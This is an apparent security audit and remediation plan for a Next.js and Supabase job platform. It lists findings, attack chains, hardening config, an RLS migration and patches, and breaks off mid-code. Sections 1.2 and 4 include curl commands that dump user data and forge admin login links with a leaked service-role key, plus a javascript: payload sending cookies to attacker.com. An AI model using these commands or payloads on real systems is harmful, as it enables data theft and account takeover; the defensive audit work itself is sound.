# Consolidated Security Audit & Remediation Plan — VacancyServices

**Date:** September 2026  
**Target Platform:** Next.js 14 App Router, Supabase (PostgreSQL 15 + GoTrue + Storage), Vercel Serverless  
**Target Domain:** `vacancyservices.online` / `vacancyservices.com`  
**Audit Scope:** Full repository review across frontend client components, server route handlers, edge middleware, database migrations, Python crawlers, and deployment configuration.  
**Verdict:** **NOT LAUNCH-READY (CRITICAL AUTHORIZATION & SECRETS BREACH)**

---

## 1. Executive Summary

VacancyServices possesses strong initial engineering primitives—including strict TypeScript compilation, structured route handlers, dynamic metadata, magic-byte PDF inspection, and a signed PayU payment callback. However, the application's entire security and authorization model is currently **completely void**.

### 1.1 The Master Vulnerability: `service_role` Exposed as `NEXT_PUBLIC`

A decode of the JWT tokens in the active environment reveals:

```
NEXT_PUBLIC_SUPABASE_ANON_KEY  ==>  role: "service_role"  (Bypasses ALL RLS)
SUPABASE_SERVICE_ROLE_KEY      ==>  role: "service_role"
```

In [`lib/supabase.ts:30`](file:///Users/lakshyadeep/Documents/jobtrue-github/lib/supabase.ts#L30), `process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY` is passed directly into `createBrowserClient()`. Because Next.js inlines any environment variable prefixed with `NEXT_PUBLIC_` directly into the client-side JavaScript bundle, the **Supabase administrative `service_role` secret is published to the public internet on every page load**.

### 1.2 The 5-Minute Compromise Chain

1. **Extraction (10 seconds):** An unauthenticated user visits `https://vacancyservices.online/jobs`, opens Browser DevTools Console, and runs:
   ```javascript
   console.log(process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY);
   // Or inspects the network request headers to *.supabase.co
   ```
2. **Global Exfiltration (60 seconds):** Because the `service_role` key explicitly instructs Supabase PostgREST to bypass all Row Level Security (RLS) policies:
   ```bash
   # Exfiltrate every candidate's resume, phone number, email, and CGPA
   curl "https://<PROJECT-REF>.supabase.co/rest/v1/candidates?select=*" \
     -H "apikey: <LEAKED_SERVICE_ROLE_KEY>" \
     -H "Authorization: Bearer <LEAKED_SERVICE_ROLE_KEY>"
   ```
3. **Full Account Takeover (60 seconds):** The attacker leverages Supabase's admin GoTrue endpoints to forge authentication tokens for any user, admin, or recruiter:
   ```bash
   curl "https://<PROJECT-REF>.supabase.co/auth/v1/admin/generate_link" \
     -H "apikey: <LEAKED_SERVICE_ROLE_KEY>" \
     -H "Authorization: Bearer <LEAKED_SERVICE_ROLE_KEY>" \
     -H "Content-Type: application/json" \
     -d '{"type":"magiclink","email":"admin@vacancyservices.online"}'
   ```
4. **Data Destruction (30 seconds):** The attacker issues unconstrained `DELETE` or `TRUNCATE` requests across `jobs`, `applications`, and `subscriptions`.

Furthermore, live Supabase and Google Gemini credentials have been committed across git history in `crawler/.env.template` and `.env` files. While the repository is currently private, key rotation and history remediation remain mandatory before production go-live.

---

## 2. Threat Model & Trust Boundaries

```
[Public Internet / Untrusted Client]
                 │
                 ▼  [Boundary 1: Edge Network]
      Next.js Edge Middleware (middleware.ts)
                 │  - Path regex checks, sb-* cookie presence
                 │  - SSR Cookie forwarding
                 ▼  [Boundary 2: Serverless Compute]
        Vercel Serverless Functions (app/api/*)
                 │  - Session authentication & user resolution
                 │  - Input sanitization & business logic
       ┌─────────┴─────────┬───────────────────┐
       ▼                   ▼                   ▼
 [Boundary 3]        [Boundary 4]        [Boundary 5]
Supabase Platform    AI Gateway Layer    Payment Provider
 (PostgreSQL/Auth)   (Gemini/Groq/Free)   (PayU India)
```

| Boundary | Components Involved | Assumptions & Attacker Capabilities |
| :--- | :--- | :--- |
| **Boundary 1: Edge Network** | `middleware.ts`, Vercel Edge Runtime | Attacker can manipulate headers (`Origin`, `Referer`, `Cookie`), tamper with query parameters (`?role=`, `?sort=`), and invoke unauthenticated routes. |
| **Boundary 2: Serverless Compute** | Next.js Route Handlers (`app/api/*`) | Cold starts isolate memory; module-level variables (`Map`, in-memory caches) are non-persistent across concurrent requests. Body sizes capped at 4.5 MB. |
| **Boundary 3: Managed Persistence** | Supabase REST, Auth, PostgreSQL RLS | PostgREST enforces RLS *only* if requests use the authenticated `anon` role. If `service_role` is supplied, all RLS rules are ignored. |
| **Boundary 4: AI Model Gateway** | Google Gemini 2.5 Flash, Groq Cloud, FreeLLMAPI | External APIs billed per token/request. Without server-side atomic quotas, attackers can cause financial denial-of-service (FDOS). |
| **Boundary 5: Payment Processing** | PayU Hosted Checkout & Webhooks | Client-side amounts can be modified before checkout redirection. Webhooks must be verified using reverse cryptographic SHA-512 signatures. |

---

## 3. Findings Register

| ID | Sev | Category | Title | File & Line | CVSS 3.1 | Effort |
| :--- | :--- | :--- | :--- | :--- | :--- | :--- |
| **VS-SEC-01** | **CRIT** | Secrets | `service_role` key exposed as `NEXT_PUBLIC` | [`lib/supabase.ts:30`](file:///Users/lakshyadeep/Documents/jobtrue-github/lib/supabase.ts#L30) | 10.0 | S |
| **VS-SEC-02** | **CRIT** | Secrets | Live Supabase Admin & Gemini keys committed to Git | `crawler/.env.template:2-3` | 9.8 | S |
| **VS-SEC-03** | **CRIT** | Access Control | Missing RLS on core tables (`users`, `candidates`, `jobs`, `job_applications`, `match_scores`) | Database / UI only | 9.8 | M |
| **VS-SEC-04** | **CRIT** | DoS / Auth | Unauthenticated `/api/score-all-jobs` full table scan (`maxDuration=300`) | [`app/api/score-all-jobs/route.ts:5`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/score-all-jobs/route.ts#L5) | 9.1 | S |
| **VS-SEC-05** | **CRIT** | IDOR | Recruiter Applicant Endpoint leaks all candidate PII to any authenticated user | [`app/api/recruiter/applications/[jobId]/route.ts:16`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/recruiter/applications/[jobId]/route.ts#L16) | 8.8 | S |
| **VS-SEC-06** | **CRIT** | IDOR | Unrestricted candidate profile exfiltration by UUID | `app/api/recruiter/candidates/[id]/route.ts` | 8.5 | S |
| **VS-SEC-07** | **CRIT** | Payments | Client-controlled transaction amount permits ₹1 Ultra subscription | [`app/api/payment/initiate/route.ts:28`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/payment/initiate/route.ts#L28) | 8.6 | M |
| **VS-SEC-08** | **CRIT** | Privilege Escalation | Self-registration as Recruiter via client-supplied `?role=` query parameter | [`components/auth/signup-form.tsx:57`](file:///Users/lakshyadeep/Documents/jobtrue-github/components/auth/signup-form.tsx#L57) | 8.2 | M |
| **VS-SEC-09** | **HIGH** | SSRF | Server-side `fetch()` constructed from attacker-controlled `Origin` / `Referer` headers | [`app/api/extract-resume/route.ts:198`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/extract-resume/route.ts#L198) | 7.5 | S |
| **VS-SEC-10** | **HIGH** | Financial DoS | Anonymous users bypass AI rate limiting in `/api/copilot/chat` | [`app/api/copilot/chat/route.ts:36`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/copilot/chat/route.ts#L36) | 7.5 | S |
| **VS-SEC-11** | **HIGH** | Business Logic | Rate limits inverted (Free users get 10,000/day vs Pro 20/day) | [`lib/plans.ts:2`](file:///Users/lakshyadeep/Documents/jobtrue-github/lib/plans.ts#L2) | 7.1 | S |
| **VS-SEC-12** | **HIGH** | Injection | Stored XSS / Malicious Protocol URI via unvalidated `apply_url` (`javascript:`) | [`crawler/pipeline.py:137`](file:///Users/lakshyadeep/Documents/jobtrue-github/crawler/pipeline.py#L137) | 8.1 | S |
| **VS-SEC-13** | **HIGH** | Dependencies | Deprecated dependencies with active CVEs (`next@14.2.3`) | [`package.json:28`](file:///Users/lakshyadeep/Documents/jobtrue-github/package.json#L28) | 7.5 | M |
| **VS-SEC-14** | **BLOCKER**| Legal / Compliance | Missing legal pages (`/terms`, `/privacy`, `/refund-policy`) | PayU Merchant Requirements | N/A | S |
| **VS-SEC-15** | **HIGH** | Performance | `/jobs?sort=match` loads 21,900+ rows into Node.js memory | [`app/jobs/page.tsx:84`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/jobs/page.tsx#L84) | 7.5 | M |
| **VS-SEC-16** | **HIGH** | Information Leak | `jobs_with_scores` SQL view granted to `anon` role | [`jobs_view_migration.sql:16`](file:///Users/lakshyadeep/Documents/jobtrue-github/jobs_view_migration.sql#L16) | 7.3 | S |
| **VS-SEC-17** | **HIGH** | Data Integrity | `job_applications` table & `increment_applicant_count` RPC missing from git migrations | [`app/api/apply-job/route.ts:118`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/apply-job/route.ts#L118) | 7.0 | S |
| **VS-SEC-18** | **MED** | Reliability | Missing Next.js error boundaries, missing favicon / OG assets | `app/error.tsx`, `app/not-found.tsx` | 5.3 | S |

---

## 4. Attack-Chain Narratives

### Chain 1: Anonymous Visitor to Complete Database Exfiltration & Account Takeover
```
[Unauthenticated Attacker]
       │ 1. GET /jobs -> Inspect JS bundle -> Find NEXT_PUBLIC_SUPABASE_ANON_KEY
       ▼
[Decoded Key: role === "service_role"]
       │ 2. Direct REST request to Supabase API
       ▼
[Exfiltrate 100% of candidates, resumes, phones, emails, applications]
       │ 3. Call GoTrue admin endpoint /auth/v1/admin/generate_link
       ▼
[Impersonate Platform Admin / Recruiters] -> Full Control
```

### Chain 2: Unauthenticated Caller to Unbounded AI Spend (FDOS)
1. `/api/copilot/chat` guards rate limits inside `if (user) { ... }`.
2. An attacker sends automated HTTP requests omitting authentication cookies.
3. The route proceeds directly to `safeGenerateContent()`, invoking Gemini 2.5 Flash on every request.
4. With zero cost, an attacker runs millions of requests, burning API credits and exhausting the developer's Google Cloud quota.

### Chain 3: Price Tampering (₹1 for Ultra Plan)
1. In [`app/api/payment/initiate/route.ts:28`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/payment/initiate/route.ts#L28), the server reads `{ plan, amount, planName }` from the client request body.
2. The user passes `plan: "ultra"` and `amount: "1.00"`.
3. The server computes PayU's SHA-512 hash using `amount: 1.00` and creates a pending subscription record.
4. The user completes the ₹1 transaction on PayU.
5. PayU posts back to `/api/payment/webhook`. The webhook checks the SHA-512 hash (which matches ₹1.00) and reads `udf1` (`"ultra"`), activating the 1-year Ultra plan for ₹1.

### Chain 4: Recruiter Role Escalation & Global Applicant Exfiltration
1. User registers via `/signup`, supplying `role: "recruiter"` in user metadata.
2. User logs in. In [`app/api/recruiter/applications/[jobId]/route.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/recruiter/applications/[jobId]/route.ts), the route checks if the user is authenticated, but **never verifies whether the user owns the `jobId`**.
3. The attacker iterates through valid `jobId` UUIDs, dumping candidate names, phone numbers, resume URLs, and match scores across all companies on the platform.

### Chain 5: Stored XSS via Malicious Job Links
1. Crawler or manual job poster supplies `apply_url = "javascript:fetch('https://attacker.com/steal?c='+document.cookie)"`.
2. Candidate clicks *"Apply Now"* on the Job Details page.
3. The client executes `window.open(data.apply_url, "_blank")`, executing malicious JavaScript within the session context.

---

## 5. Vercel Serverless Architecture Constraints

Deploying on Vercel introduces runtime behavior fundamentally different from a persistent container or VPS:

1. **4.5 MB Payload Limit vs App's 5.0 MB Check:**
   - Vercel rejects HTTP request bodies exceeding 4.5 MB at the edge gateway before function invocation.
   - In [`app/api/extract-resume/route.ts:57`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/extract-resume/route.ts#L57), the check `if (file.size > 5 * 1024 * 1024)` is dead code. Uploads between 4.5 MB and 5.0 MB return unhandled Vercel 413 platform errors.
2. **In-Memory Rate Limiters are Completely Inert:**
   - In-memory `Map` instances in `extract-resume` and `candidate/save-job` are created per isolate.
   - On Vercel, every cold start instantiates a fresh memory space. Concurrent requests route to parallel containers. Attackers bypass in-memory counters effortlessly.
3. **`maxDuration = 300` Execution Ceiling:**
   - [`app/api/score-all-jobs/route.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/app/api/score-all-jobs/route.ts) sets `export const maxDuration = 300`.
   - On Vercel Hobby tier, serverless execution terminates abruptly after **10 to 60 seconds** with an uncatchable `FUNCTION_INVOCATION_TIMEOUT` 504.
4. **Build-Time Inlining of `NEXT_PUBLIC_*`:**
   - Because Vercel generates preview URLs on every commit, having `service_role` in `NEXT_PUBLIC_SUPABASE_ANON_KEY` published the administrative secret to every branch preview build.
5. **Cross-Region Database Latency:**
   - If Vercel functions deploy in `iad1` (Washington DC) while Supabase is hosted in `ap-south-1` (Mumbai), every sequential database query incurs 180ms+ round-trip latency. Ingesting or scoring 30 jobs sequentially adds 5.4 seconds of pure network idle time.

---

## 6. Vercel Configuration Diff (`vercel.json`)

To harden the Vercel deployment, enforce regional co-location, and declare security headers, apply this `vercel.json` at repository root:

```json
{
  "$schema": "https://openapi.vercel.sh/vercel.json",
  "framework": "nextjs",
  "regions": ["bom1"],
  "headers": [
    {
      "source": "/(.*)",
      "headers": [
        {
          "key": "X-Content-Type-Options",
          "value": "nosniff"
        },
        {
          "key": "X-Frame-Options",
          "value": "DENY"
        },
        {
          "key": "Referrer-Policy",
          "value": "strict-origin-when-cross-origin"
        },
        {
          "key": "Strict-Transport-Security",
          "value": "max-age=63072000; includeSubDomains; preload"
        },
        {
          "key": "Permissions-Policy",
          "value": "camera=(), microphone=(), geolocation=(), payment=(self)"
        }
      ]
    }
  ]
}
```

---

## 7. Key Rotation Runbook

Follow this sequential checklist to contain the credential breach without requiring destructive database reconstruction:

### Step 1: Rotate Supabase Keys
1. Open **Supabase Dashboard** → Select Project → **Project Settings** → **API**.
2. Under **Project API keys**, click **Reset service_role key**.
   *Note: This immediately invalidates the leaked administrative key across all environments.*
3. Copy the **new `anon` public key** (`role: "anon"`).
4. Copy the **new `service_role` secret key** (`role: "service_role"`).
5. Update your local `.env.local` and your Vercel Project Environment Variables:
   - `NEXT_PUBLIC_SUPABASE_ANON_KEY` = `<NEW_ANON_KEY>`
   - `SUPABASE_SERVICE_ROLE_KEY` = `<NEW_SERVICE_ROLE_KEY>`

### Step 2: Add Build-Time Role Assertion
In [`lib/supabase.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/lib/supabase.ts), add a startup guard to ensure an admin key is never again assigned to `NEXT_PUBLIC_`:

```typescript
function assertAnonKey(key: string) {
  try {
    const payload = JSON.parse(Buffer.from(key.split(".")[1], "base64").toString());
    if (payload.role !== "anon") {
      throw new Error(`CRITICAL CONFIG ERROR: NEXT_PUBLIC_SUPABASE_ANON_KEY has role '${payload.role}'. Must be 'anon'. Build halted.`);
    }
  } catch (e: any) {
    if (process.env.NODE_ENV === "production") throw e;
  }
}

if (process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY) {
  assertAnonKey(process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY);
}
```

### Step 3: Rotate Gemini & Groq Keys
1. Navigate to **Google AI Studio** (`aistudio.google.com`) → **Get API Key** → Revoke current key and generate a fresh key.
2. In Google Cloud Console, configure a hard budget alert / daily spend quota on the Gemini API.
3. Navigate to **Groq Console** (`console.groq.com`) → **API Keys** → Revoke and regenerate.
4. Update `GEMINI_API_KEY` and `GROQ_API_KEY` in Vercel and `crawler/.env`.

### Step 4: Git History Purge & Sanitization
Purge tracked secrets and templates from git history:

```bash
# Install git-filter-repo if needed
brew install git-filter-repo

# Strip the live template from all branches and history
git filter-repo --path crawler/.env.template --invert-paths --force

# Remove any tracked log files, pyc files, and temporary artifacts
git rm -r --cached crawler/__pycache__ 2>/dev/null || true
git rm --cached crawler/*.log 2>/dev/null || true

# Force-push to remote repository
git push origin --all --force
git push origin --tags --force
```

### Step 5: Update `.gitignore`
Verify `.gitignore` contains:
```gitignore
*.env
*.env*.local
*.template
crawler/.env
*.log
__pycache__/
*.pyc
```

---

## 8. Complete Database & Security Migration Script

Run this SQL script in the **Supabase SQL Editor** to establish complete Row Level Security, create missing tables and constraints, add performance indexes, and install atomic stored procedures.

```sql
-- ==============================================================================
-- VACANCYSERVICES MASTER SECURITY & DATA MODEL MIGRATION (Phase 1 & 2)
-- ==============================================================================

-- 1. Ensure required extensions
CREATE EXTENSION IF NOT EXISTS "uuid-ossp";
CREATE EXTENSION IF NOT EXISTS "pg_trgm";

-- 2. Core Users Table
CREATE TABLE IF NOT EXISTS public.users (
    id UUID PRIMARY KEY REFERENCES auth.users(id) ON DELETE CASCADE,
    email TEXT NOT NULL UNIQUE,
    role TEXT NOT NULL DEFAULT 'candidate' CHECK (role IN ('candidate', 'recruiter', 'admin')),
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- 3. Core Candidates Table
CREATE TABLE IF NOT EXISTS public.candidates (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    user_id UUID NOT NULL REFERENCES public.users(id) ON DELETE CASCADE UNIQUE,
    phone TEXT,
    resume_url TEXT,
    resume_text TEXT,
    skills TEXT[] DEFAULT '{}',
    resume_skills TEXT[] DEFAULT '{}',
    experience_years NUMERIC DEFAULT 0,
    college TEXT,
    cgpa NUMERIC,
    city TEXT,
    plan TEXT NOT NULL DEFAULT 'free' CHECK (plan IN ('free', 'pro', 'premium', 'ultra')),
    plan_expires_at TIMESTAMPTZ,
    monthly_applies INT DEFAULT 0,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- 4. Core Recruiters Table
CREATE TABLE IF NOT EXISTS public.recruiters (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    user_id UUID NOT NULL REFERENCES public.users(id) ON DELETE CASCADE UNIQUE,
    company_name TEXT NOT NULL,
    company_website TEXT,
    industry TEXT,
    company_size TEXT,
    description TEXT,
    plan TEXT NOT NULL DEFAULT 'recruiter_free' CHECK (plan IN ('recruiter_free', 'recruiter_pro')),
    plan_expires_at TIMESTAMPTZ,
    verified BOOLEAN NOT NULL DEFAULT false,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW()
);

-- 5. Core Jobs Table & Constraints
CREATE TABLE IF NOT EXISTS public.jobs (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    recruiter_id UUID REFERENCES public.recruiters(id) ON DELETE SET NULL,
    title TEXT NOT NULL,
    company TEXT NOT NULL,
    city TEXT,
    state TEXT,
    category TEXT DEFAULT 'Other',
    description TEXT,
    skills_required TEXT[] DEFAULT '{}',
    experience_required TEXT,
    salary_range TEXT,
    apply_url TEXT NOT NULL,
    source_url TEXT,
    source_type TEXT DEFAULT 'crawler',
    is_active BOOLEAN NOT NULL DEFAULT true,
    is_manual_post BOOLEAN NOT NULL DEFAULT false,
    applicant_count INT NOT NULL DEFAULT 0,
    max_applicants INT,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    expires_at TIMESTAMPTZ DEFAULT (NOW() + INTERVAL '30 days')
);

-- Ensure Unique Constraints on Job URLs
DO $$ BEGIN
    IF NOT EXISTS (SELECT 1 FROM pg_constraint WHERE conname = 'unique_apply_url') THEN
        ALTER TABLE public.jobs ADD CONSTRAINT unique_apply_url UNIQUE (apply_url);
    END IF;
    IF NOT EXISTS (SELECT 1 FROM pg_constraint WHERE conname = 'unique_source_url') THEN
        CREATE UNIQUE INDEX IF NOT EXISTS idx_jobs_source_url_unique ON public.jobs (source_url) WHERE source_url IS NOT NULL;
    END IF;
END $$;

-- 6. Core Job Applications Table
CREATE TABLE IF NOT EXISTS public.job_applications (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    candidate_id UUID NOT NULL REFERENCES public.candidates(id) ON DELETE CASCADE,
    job_id UUID NOT NULL REFERENCES public.jobs(id) ON DELETE CASCADE,
    recruiter_id UUID REFERENCES public.recruiters(id) ON DELETE SET NULL,
    status TEXT NOT NULL DEFAULT 'applied' CHECK (status IN ('applied', 'shortlisted', 'rejected', 'in_review', 'hired')),
    applied_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    notes TEXT,
    CONSTRAINT unique_candidate_job_application UNIQUE (candidate_id, job_id)
);

-- 7. Core Match Scores Table
CREATE TABLE IF NOT EXISTS public.match_scores (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    candidate_id UUID NOT NULL REFERENCES public.candidates(id) ON DELETE CASCADE,
    job_id UUID NOT NULL REFERENCES public.jobs(id) ON DELETE CASCADE,
    score INT NOT NULL CHECK (score >= 0 AND score <= 100),
    matched_skills TEXT[] DEFAULT '{}',
    missing_skills TEXT[] DEFAULT '{}',
    one_line_reason TEXT,
    computed_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    CONSTRAINT unique_candidate_job_match UNIQUE (candidate_id, job_id)
);

-- 8. Subscriptions Table
CREATE TABLE IF NOT EXISTS public.subscriptions (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    candidate_id UUID REFERENCES public.candidates(id) ON DELETE CASCADE,
    recruiter_id UUID REFERENCES public.recruiters(id) ON DELETE CASCADE,
    plan TEXT NOT NULL,
    plan_started_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    plan_expires_at TIMESTAMPTZ,
    payu_txn_id TEXT NOT NULL UNIQUE,
    payu_payment_id TEXT,
    amount NUMERIC(10, 2) NOT NULL,
    status TEXT NOT NULL DEFAULT 'pending',
    product_info TEXT,
    created_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    CONSTRAINT chk_sub_owner CHECK (
        (candidate_id IS NOT NULL AND recruiter_id IS NULL) OR 
        (candidate_id IS NULL AND recruiter_id IS NOT NULL)
    )
);

-- 9. AI Usage Table
CREATE TABLE IF NOT EXISTS public.ai_usage (
    id UUID PRIMARY KEY DEFAULT gen_random_uuid(),
    user_id UUID NOT NULL REFERENCES auth.users(id) ON DELETE CASCADE,
    date DATE NOT NULL,
    count INT NOT NULL DEFAULT 0,
    updated_at TIMESTAMPTZ NOT NULL DEFAULT NOW(),
    CONSTRAINT ai_usage_user_date_unique UNIQUE (user_id, date)
);

-- ==============================================================================
-- ATOMIC STORED PROCEDURES (RPCs)
-- ==============================================================================

-- Atomic AI Usage Increment (Replaces racy read-then-write)
CREATE OR REPLACE FUNCTION public.increment_ai_usage(p_user_id UUID, p_date DATE)
RETURNS INT AS $$
DECLARE
    v_count INT;
BEGIN
    INSERT INTO public.ai_usage (user_id, date, count, updated_at)
    VALUES (p_user_id, p_date, 1, NOW())
    ON CONFLICT (user_id, date) 
    DO UPDATE SET count = public.ai_usage.count + 1, updated_at = NOW()
    RETURNING count INTO v_count;
    
    RETURN v_count;
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;

-- Atomic Applicant Counter Increment with Max Cap Check
CREATE OR REPLACE FUNCTION public.apply_and_increment_applicant(
    p_candidate_id UUID,
    p_job_id UUID,
    p_recruiter_id UUID
)
RETURNS JSON AS $$
DECLARE
    v_job RECORD;
    v_new_app_id UUID;
BEGIN
    -- Lock job row for update
    SELECT id, applicant_count, max_applicants, apply_url 
    INTO v_job 
    FROM public.jobs 
    WHERE id = p_job_id AND is_active = true 
    FOR UPDATE;

    IF NOT FOUND THEN
        RETURN json_build_object('success', false, 'error', 'Job not found or inactive');
    END IF;

    IF v_job.max_applicants IS NOT NULL AND v_job.applicant_count >= v_job.max_applicants THEN
        RETURN json_build_object('success', false, 'error', 'Applicant limit reached for this position');
    END IF;

    -- Insert Application
    INSERT INTO public.job_applications (candidate_id, job_id, recruiter_id, status)
    VALUES (p_candidate_id, p_job_id, p_recruiter_id, 'applied')
    RETURNING id INTO v_new_app_id;

    -- Increment Count
    UPDATE public.jobs 
    SET applicant_count = applicant_count + 1 
    WHERE id = p_job_id;

    RETURN json_build_object('success', true, 'apply_url', v_job.apply_url);
EXCEPTION
    WHEN unique_violation THEN
        RETURN json_build_object('success', false, 'error', 'Already applied to this job');
END;
$$ LANGUAGE plpgsql SECURITY DEFINER;

-- ==============================================================================
-- ROW LEVEL SECURITY (RLS) POLICIES
-- ==============================================================================

-- Enable RLS across all tables
ALTER TABLE public.users ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.candidates ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.recruiters ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.jobs ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.job_applications ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.match_scores ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.subscriptions ENABLE ROW LEVEL SECURITY;
ALTER TABLE public.ai_usage ENABLE ROW LEVEL SECURITY;

-- users: Users can only view their own record; no client writes (handled via auth triggers)
DROP POLICY IF EXISTS "users_self_read" ON public.users;
CREATE POLICY "users_self_read" ON public.users FOR SELECT TO authenticated
USING (id = auth.uid());

-- candidates: Candidate can read/update their own profile
DROP POLICY IF EXISTS "candidates_self_manage" ON public.candidates;
CREATE POLICY "candidates_self_manage" ON public.candidates FOR ALL TO authenticated
USING (user_id = auth.uid()) WITH CHECK (user_id = auth.uid());

-- recruiters: Recruiter can read/update their own profile
DROP POLICY IF EXISTS "recruiters_self_manage" ON public.recruiters;
CREATE POLICY "recruiters_self_manage" ON public.recruiters FOR ALL TO authenticated
USING (user_id = auth.uid()) WITH CHECK (user_id = auth.uid());

-- jobs: Anyone can read active jobs; Recruiters can manage only their own jobs
DROP POLICY IF EXISTS "jobs_public_read" ON public.jobs;
CREATE POLICY "jobs_public_read" ON public.jobs FOR SELECT TO anon, authenticated
USING (is_active = true);

DROP POLICY IF EXISTS "jobs_recruiter_write" ON public.jobs;
CREATE POLICY "jobs_recruiter_write" ON public.jobs FOR ALL TO authenticated
USING (recruiter_id IN (SELECT id FROM public.recruiters WHERE user_id = auth.uid()))
WITH CHECK (recruiter_id IN (SELECT id FROM public.recruiters WHERE user_id = auth.uid()));

-- job_applications: Candidates see their own applications; Recruiters see applications to their jobs
DROP POLICY IF EXISTS "applications_candidate_read" ON public.job_applications;
CREATE POLICY "applications_candidate_read" ON public.job_applications FOR SELECT TO authenticated
USING (candidate_id IN (SELECT id FROM public.candidates WHERE user_id = auth.uid()));

DROP POLICY IF EXISTS "applications_recruiter_read" ON public.job_applications;
CREATE POLICY "applications_recruiter_read" ON public.job_applications FOR SELECT TO authenticated
USING (recruiter_id IN (SELECT id FROM public.recruiters WHERE user_id = auth.uid()));

-- match_scores: Candidates see only their own match scores
DROP POLICY IF EXISTS "match_scores_self" ON public.match_scores;
CREATE POLICY "match_scores_self" ON public.match_scores FOR SELECT TO authenticated
USING (candidate_id IN (SELECT id FROM public.candidates WHERE user_id = auth.uid()));

-- subscriptions: Owners see their subscriptions
DROP POLICY IF EXISTS "subscriptions_candidate_read" ON public.subscriptions;
CREATE POLICY "subscriptions_candidate_read" ON public.subscriptions FOR SELECT TO authenticated
USING (candidate_id IN (SELECT id FROM public.candidates WHERE user_id = auth.uid()));

DROP POLICY IF EXISTS "subscriptions_recruiter_read" ON public.subscriptions;
CREATE POLICY "subscriptions_recruiter_read" ON public.subscriptions FOR SELECT TO authenticated
USING (recruiter_id IN (SELECT id FROM public.recruiters WHERE user_id = auth.uid()));

-- ai_usage: Users read their own AI quota usage
DROP POLICY IF EXISTS "ai_usage_self" ON public.ai_usage;
CREATE POLICY "ai_usage_self" ON public.ai_usage FOR SELECT TO authenticated
USING (user_id = auth.uid());

-- Service role bypass for backend APIs
CREATE POLICY "service_role_users" ON public.users FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_candidates" ON public.candidates FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_recruiters" ON public.recruiters FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_jobs" ON public.jobs FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_applications" ON public.job_applications FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_match_scores" ON public.match_scores FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_subscriptions" ON public.subscriptions FOR ALL TO service_role USING (true);
CREATE POLICY "service_role_ai_usage" ON public.ai_usage FOR ALL TO service_role USING (true);

-- Revoke anon on jobs_with_scores view
REVOKE ALL ON public.jobs_with_scores FROM anon;
GRANT SELECT ON public.jobs_with_scores TO authenticated;

-- ==============================================================================
-- PERFORMANCE & TRIGRAM SEARCH INDEXES
-- ==============================================================================
CREATE INDEX IF NOT EXISTS idx_jobs_active_created ON public.jobs (is_active, created_at DESC);
CREATE INDEX IF NOT EXISTS idx_jobs_city_trgm ON public.jobs USING gin (city gin_trgm_ops);
CREATE INDEX IF NOT EXISTS idx_jobs_title_trgm ON public.jobs USING gin (title gin_trgm_ops);
CREATE INDEX IF NOT EXISTS idx_jobs_company_trgm ON public.jobs USING gin (company gin_trgm_ops);
CREATE INDEX IF NOT EXISTS idx_jobs_skills_gin ON public.jobs USING gin (skills_required);
CREATE INDEX IF NOT EXISTS idx_match_scores_lookup ON public.match_scores (candidate_id, job_id);
```

---

## 9. Critical Fix Patches

### 9.1 Single Source of Truth for Plans ([`lib/plans.ts`](file:///Users/lakshyadeep/Documents/jobtrue-github/lib/plans.ts))

Replace the disparate hardcoded values with a centralized catalog:

```typescript
export interface PlanConfig {
  name: string;
  pricePaise: number;
  monthsValid: number;
  dailyApplications: number;
  dailyAiCalls: number;
  maxJobs?: number;
}

export const CANDIDATE_PLANS: Record<string, PlanConfig> = {
  free: {
    name: "Free",
    pricePaise: 0,
    monthsValid: 0,
    dailyApplications: 5,
    dailyAiCalls: 10,
  },
  pro: {
    name: "Pro",
    pricePaise: 9900, // ₹99
    monthsValid: 1,
    dailyApplications: 20,
    dailyAiCalls: 50,
  },
  premium: {
    name: "Premium",
    pricePaise: 19900, // ₹199
    monthsValid: 3,
    dailyApplications: 50,
    dailyAiCalls: 150,
  },
  ultra: {
    name: "Ultra",
    pricePaise: 39900, // ₹399
    monthsValid: 12,
    dailyApplications: 500,
    dailyAiCalls: 500,
  },
} as const;

export const RECRUITER_PLANS: Record<string, PlanConfig> = {
  recruiter_free: {
    name: "Starter",
    pricePaise: 0,
    monthsValid: 0,
    dailyApplications: 0,
    dailyAiCalls: 20,
